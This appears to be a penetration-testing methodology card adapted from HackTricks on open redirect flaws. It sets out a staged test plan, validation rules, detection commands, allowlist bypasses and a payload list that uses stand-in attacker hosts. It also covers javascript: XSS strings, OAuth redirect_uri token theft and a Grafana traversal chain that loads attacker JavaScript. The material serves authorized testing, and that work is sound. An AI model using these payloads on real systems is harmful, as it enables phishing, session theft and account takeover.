# Open Redirect (+ XSS / OAuth / traversal pivots)

`pentesting-web/open-redirect.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/open-redirect.md)

> An app redirects to a user-controlled destination without proper allowlisting, enabling off-site navigation that pivots to javascript:-scheme XSS, OAuth authorization-code/token theft (ATO), and fragment-smuggling + path-traversal chains against SPA redirect gadgets.

## Fire when you see (fingerprints)
- Redirect parameters: next, url, target, rurl, dest, destination, redir, redirect_uri, redirect_url, redirect, return, returnTo, return_to, continue, checkout_url, go, goto, callback_url, image_url, u, q, link, src, location, ReturnUrl, RedirectUrl (full list in page)
- Response Location header echoing the input param
- OAuth/SSO redirect_uri / returnTo / RelayState allowlists
- Path-style redirectors /redirect/{payload}, /out/{payload}, /cgi-bin/redirect.cgi
- Client-side sinks: location.assign/replace/href, window.open, history.pushState/replaceState, meta refresh, URLSearchParams(location.search).get('next')
- Go url.Parse + raw redirect; Next.js dynamic redirect destinations


## Test Plan
> Senior-tester execution order for open redirect (+ XSS / OAuth / traversal pivots). Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* find a redirect sink — a param from the list (`next`,`url`,`returnTo`,`redirect_uri`,`dest`,`continue`,`checkout_url`… Fire-when-you-see) echoed into a `Location:` header, a path-style redirector (`/out/{x}`), or a client-side sink (`location.assign/replace/href`, `window.open`, meta-refresh) · *expect:* input reaches a navigation target · *→* pass: P1 · fail: no redirect sink, stop.
- [P0.2] proxy on; use only attacker hosts you control as the off-site destination; baseline the redirect with an in-site value and record the exact `Location:`/JS behavior.

**P1 · Surface mapping**
- [P1.1] server-side redirectors — every param that echoes into `Location:`; include path-style `/redirect/{payload}`, `/cgi-bin/redirect.cgi`.
- [P1.2] client-side redirectors — JS sinks and meta-refresh (phishing-exploitable even with no `Location:` header).
- [P1.3] security-flow allowlists — OAuth `redirect_uri`, SSO `returnTo`, `RelayState` (highest value — the OAuth pivot; repeat already-authenticated for silent approval).

**P2 · Detection probes**
- [P2.1] *do:* `curl -sI 'https://target/redirect?url=//evil.example' | grep -i '^Location:'` · *expect:* `Location: //evil.example` (off-site) · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* harvest historical URLs (gau/wayback/katana), grep the param list, fuzz with OpenRedireX across the sinks · *expect:* at least one param reflects an off-site host into the redirect · *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* `rg` built JS for `location.(assign|replace|href)|window.open|returnUrl|next=` and drive the DOM sink directly · *expect:* client-side navigation to the attacker value (no server `Location` needed) · *→* pass: P3 · fail: class absent, stop.

**P3 · Confirmation**
- [P3.1] *do:* baseline in-site value vs one-changed-variable `//attacker.tld` you control · *expect:* browser leaves the origin and lands on your host — deterministic off-site navigation · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* defeat a weak allowlist — scheme-relative `//attacker`, userinfo `trusted@attacker`, backslash `trusted\@attacker`, parser-differential `trusted[@attacker`, host-notation loopback (Bypasses/Payloads) · *expect:* attacker origin survives the check and is navigated to · *→* pass: P4.2 / P5.
- [P4.2] *do:* `javascript:` scheme with benign payload — `javascript://%250Aalert(1)//` (Payloads) · *expect:* script executes in-origin after the redirect → XSS · *→* pass: P5. *floor:* benign `alert`/`console.log` marker only; no data-exfil payload.

**P5 · Escalation & chaining**
- [P5.1] *do:* open redirect in OAuth `redirect_uri` → leak auth-code/token to your host · *expect:* code/token captured → ATO · *→* ceiling: ATO; hand off to oauth-to-account-takeover.md.
- [P5.2] *do:* Grafana-style fragment-smuggle + SPA traversal — `redirectTo=/%23/..//\//attacker.com`, or the double-encoded script-loader path (Payloads, CVE-2025-6023) to coerce the dashboard loader to fetch attacker JS · *expect:* browser walks the traversal, fetches your module, executes → XSS/ATO · *→* ceiling: full XSS/ATO. *floor:* serve your OWN benign module JS (permissive CORS) that only prints a marker; no session theft beyond proving fetch+exec.
- [P5.3] *do:* redirect embedded in a CSRF defense / login `returnTo` — check whether it preserves or exposes security-sensitive state · *expect:* sensitive state leaks across the redirect · *→* pivot CSRF-validation-bypass (Related).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline vs modified request, the single changed param, raw req/resp showing the off-site `Location:`/JS navigation (or the chained code/token), and screenshot/HAR of the landing. Run the 8-gate. Severity = demonstrated ceiling: bare redirect (phishing, usually Low) vs javascript-XSS vs OAuth-ATO vs traversal-JS-exec — never score the pivot you did not land.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (exact-match allowlist, raw-input re-validation, fragment stripping) with evidence ref to this card's results and engagement memory — refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator issues the request on a FRESH connection (no cached redirect) with only the redirect param changed from an in-site baseline, and observes the response `Location:` (or the client-side navigation) carry the attacker-controlled EXTERNAL origin; the pivot rungs upgrade to their own signal (a benign DOM marker EXECUTES for `javascript:`/traversal-JS; the `code`/token actually lands at the attacker host for the OAuth rung).
- **Success shapes:** server-side `Location:` off-site via scheme-relative `//attacker`, userinfo `trusted@attacker`, backslash `trusted\@attacker`, parser-differential `trusted[@attacker`/`%5B`, host-notation loopback (`127.1`/`2130706433`/`0x7f000001`/`[::1]`), prefix/suffix flaw, path-only `/\evil`/`/..//evil`; client-side JS sink (`location.assign/replace/href`, `window.open`, `history.pushState`, meta-refresh, `hashchange`/`postMessage`) navigating off-origin with NO `Location`; `javascript:` scheme (`javascript://%250Aalert(1)//` — swap in a benign marker) → DOM marker executes in-origin; OAuth `redirect_uri` → `code`/token at attacker host; Grafana fragment-smuggle + SPA traversal (`redirectTo=/%23/..//\//attacker`, double-encoded script-loader path) → attacker module JS fetched + executed.
- **Benign proof (floor):** an attacker host you control as the destination; stop at the off-site navigation / DOM marker; serve your OWN benign module (permissive CORS) that only prints a marker — no session theft beyond proving fetch+exec; DOM marker `window.__x`/`console.log`, never `alert/confirm/prompt`.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: bare off-site redirect (phishing) = Low/Medium; `javascript:`→in-origin XSS = High; OAuth `redirect_uri`→ATO or traversal→JS-exec = Critical — score only the pivot actually landed, never the one described.
- **Fallback:** clean deterministic oracle (external-origin `Location`/navigation vs a fresh-connection in-site control; DOM marker for the `javascript:` and traversal rungs).

**Dedup:** per-input · key = host + route-template + the redirect param/sink (× pivot kind) — each redirect sink needs its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- curl -s -I 'https://target/redirect?url=//evil.example' | grep -i '^Location:'
- Gather historical URLs (gau/waybackurls/katana/hakrawler), grep redirect params, fuzz with OpenRedireX -p payloads.txt -k FUZZ
- rg sinks in built JS: location.(assign|replace|href)|window.open|history.(pushState|replaceState)|returnUrl|return_to|continue|next=
- Grep for meta-refresh and JS-location redirects (exploitable for phishing even without Location header)
- Repeat SSO attack with victim already authenticated to IdP — silent approval turns 'needs login' into one-click code/token leak


## Exploitation
- Host-notation bypass to loopback/internal: 127.1, 2130706433, 0x7f000001, 017700000001, [::1], [::ffff:127.0.0.1], trailing-dot/casing, wildcard DNS (lvh.me, 127.0.0.1.sslip.io, traefik.me, localtest.me)
- Scheme-relative //attacker.tld reuses current scheme and navigates off-site
- Userinfo trick https://trusted.tld@attacker.tld/ defeats contains/startswith checks
- Backslash confusion https://trusted.tld\@attacker.tld (backend treats \ as path, browser normalizes to / → userinfo)
- Parser-differential https://trusted.example[@attacker.example / %5B variant
- javascript: scheme → XSS after redirect (many filter bypasses via CRLF, comments, encoding)
- SVG upload with onload=window.location=...
- OAuth/OIDC: abuse open redirector in redirect_uri to leak authorization code/token → account takeover
- Grafana-style fragment smuggling: redirectTo=/%23/..//\//attacker.com — validator sees Path=/ Fragment=..., but Location built from unsanitized string emits Location: /\//attacker.com
- SPA client-side traversal: /dashboard/script/%253f%2f..%2f..%2f..%2fuser/auth-tokens/rotate — validator checks decoded/cleaned path, returns original encoded string, browser walks traversal to redirect gadget → fetch attacker JS → session theft/ATO


## Escalation
- Open redirect → reflected/DOM XSS via javascript: scheme
- Open redirect in OAuth redirect_uri → auth-code/token leak → account takeover
- Fragment-smuggle + traversal → coerce dashboard script loader to fetch attacker JS → full XSS/ATO (Grafana CVE-2025-6023)
- CSRF-defense redirect preserving/exposing security-sensitive state


## Bypasses
- Validate parsed URL but redirect raw input → encoded delimiters / parser mismatch bring attacker origin back
- Regex/glob allowlist instead of exact match → unescaped dots become wildcards (appXexample.com); Authentik CVE-2024-52289
- Wildcard host check https://app.example.com/* exploitable when any allowed path has open redirect/upload/script sink
- Prefix/suffix flaws: https://trusted.example.evil.example/ , https://evil.example/trusted.example
- Path-only acceptance: /\\evil.example , /..//evil.example
- javascript word-filter bypass via CRLF java%0d%0ascript:, double-encode javascript://%250Aalert(1), bypass FILTER_VALIDATE_URL
- Go url.Parse ignoring URL.Fragment; SPA decode-validate-return-original


## Payloads
```
//attacker.tld
https://trusted.example@evil.example/
https://trusted.example\@evil.example/
https://trusted.example[@attacker.example
javascript://%250Aalert(1)//?1
jaVAscript://whitelisted.com//%0d%0aalert(1);//
GET /user/auth-tokens/rotate?redirectTo=/%23/..//\//attacker.com
https://<grafana>/dashboard/script/%253f%2f..%2f..%2f..%2f..%2f..%2fuser%2fauth-tokens%2frotate%3fredirectTo%3d%2f%2523%2f..%2f%2f%5c%2fattacker.com%2fmodule.js
```


## Tools
- gau / waybackurls / katana / hakrawler
- OpenRedireX (fuzzer)
- Oralyzer (single-target, wayback mining, CRLF-assisted triage)
- ripgrep
- Burp


## Notes
- Treat every redirect_uri/returnTo/RelayState allowlist as high-value even when it looks strict.
- Meta-refresh / JS-location redirects with no Location header are still phishing-exploitable and sometimes chainable.
- For the Grafana chain the attacker origin must serve the module JS with permissive CORS so the browser executes it.
- Don't assume a redirect inside a CSRF defense is harmless — it can preserve/expose sensitive state.


## Related
- ssrf url-format-bypass
- oauth-to-account-takeover
- nextjs.md (redirect footguns)
- DOM-based open redirection (PortSwigger)
- CSRF validation bypass via open redirect

